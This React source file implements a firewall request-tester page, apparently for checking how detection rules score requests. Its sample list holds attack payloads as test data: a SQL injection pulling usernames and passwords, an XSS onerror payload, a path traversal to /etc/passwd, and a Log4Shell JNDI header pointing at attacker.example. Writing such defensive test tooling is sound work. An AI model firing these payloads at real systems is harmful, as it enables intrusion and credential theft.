import { FormEvent, useState } from "react";
import { api } from "../api";
import { Badge, Card, ErrorBox, Field, Page, SeverityBadge, useAction } from "../components/ui";
import type { TestResult } from "../types";

const SAMPLES: { label: string; method: string; path: string; headers: string; body: string }[] = [
  { label: "SQL injection", method: "GET", path: "/api/v1/supplements?name=1' UNION SELECT username,password FROM users--", headers: "", body: "" },
  { label: "XSS in JSON", method: "POST", path: "/api/v1/supplements/reviews", headers: "Content-Type: application/json", body: '{"review":"<img src=x onerror=alert(1)>"}' },
  { label: "Path traversal", method: "GET", path: "/api/v1/files/receipts/..%2f..%2f..%2fetc%2fpasswd", headers: "", body: "" },
  { label: "Log4Shell header", method: "GET", path: "/", headers: "X-Api-Version: ${jndi:ldap://attacker.example/a}", body: "" },
  { label: "Normal request", method: "POST", path: "/api/v1/supplements/reviews", headers: "Content-Type: application/json", body: '{"review":"Great taste, I\'ll order again"}' },
];

export default function Tester() {
  const [method, setMethod] = useState("GET");
  const [path, setPath] = useState("/");
  const [headers, setHeaders] = useState("");
  const [body, setBody] = useState("");
  const [paranoia, setParanoia] = useState("");
  const [result, setResult] = useState<TestResult | null>(null);
  const { run, busy, error } = useAction();

  async function submit(e: FormEvent) {
    e.preventDefault();
    const h: Record<string, string> = {};
    for (const line of headers.split("\n")) {
      const i = line.indexOf(":");
      if (i > 0) h[line.slice(0, i).trim()] = line.slice(i + 1).trim();
    }
    const r = await run(() => api.post<TestResult>("/tester", { method, path, headers: h, body, paranoiaLevel: paranoia ? Number(paranoia) : null }));
    if (r) setResult(r);
  }

  return (
    <Page title="Request tester">
      <p className="muted" style={{ marginTop: -8 }}>Check how the current rules, exclusions and thresholds judge a request. Nothing is sent to your backend.</p>
      <div className="grid-2">
        <Card title="Request" actions={
          <select aria-label="Load a sample" value="" onChange={(e) => { const s = SAMPLES[Number(e.target.value)]; if (s) { setMethod(s.method); setPath(s.path); setHeaders(s.headers); setBody(s.body); } }}>
            <option value="">Load a sample…</option>{SAMPLES.map((s, i) => <option key={i} value={i}>{s.label}</option>)}
          </select>}>
          <form onSubmit={submit}>
            <div className="row" style={{ alignItems: "flex-start" }}>
              <Field label="Method"><select value={method} onChange={(e) => setMethod(e.target.value)}>{["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"].map((m) => <option key={m}>{m}</option>)}</select></Field>
              <div style={{ flex: 1 }}><Field label="Path and query"><input value={path} onChange={(e) => setPath(e.target.value)} className="mono" /></Field></div>
            </div>
            <Field label="Headers" hint="One per line: Name: value"><textarea rows={4} value={headers} onChange={(e) => setHeaders(e.target.value)} /></Field>
            <Field label="Body"><textarea rows={6} value={body} onChange={(e) => setBody(e.target.value)} /></Field>
            <div className="row">
              <select value={paranoia} onChange={(e) => setParanoia(e.target.value)} aria-label="Paranoia level"><option value="">live paranoia level</option>{[1, 2, 3, 4].map((n) => <option key={n} value={n}>paranoia {n}</option>)}</select>
              <button className="primary" disabled={busy}>Inspect</button>
            </div>
          </form>
        </Card>
        <Card title="Verdict">
          <ErrorBox error={error} />
          {!result ? <div className="empty">Run a request to see which rules match.</div> : (
            <div className="stack">
              <div className="row">
                {result.attack ? <Badge tone="critical">ATTACK</Badge> : <Badge tone="good">ALLOWED</Badge>}
                <span>Score <strong>{result.score}</strong> of threshold {result.threshold}</span>
                <span className="muted">· {result.micros} µs</span>
              </div>
              {result.matches.length > 0 && (
                <div className="table-wrap">
                  <table>
                    <thead><tr><th>Rule</th><th>Severity</th><th>Where</th><th>Matched</th></tr></thead>
                    <tbody>{result.matches.map((m, i) => (
                      <tr key={i}><td><strong>{m.ruleId}</strong> {m.name}</td><td><SeverityBadge severity={m.severity} /></td><td className="mono">{m.target}</td><td><code>{m.matched}</code></td></tr>
                    ))}</tbody>
                  </table>
                </div>
              )}
            </div>
          )}
        </Card>
      </div>
    </Page>
  );
}
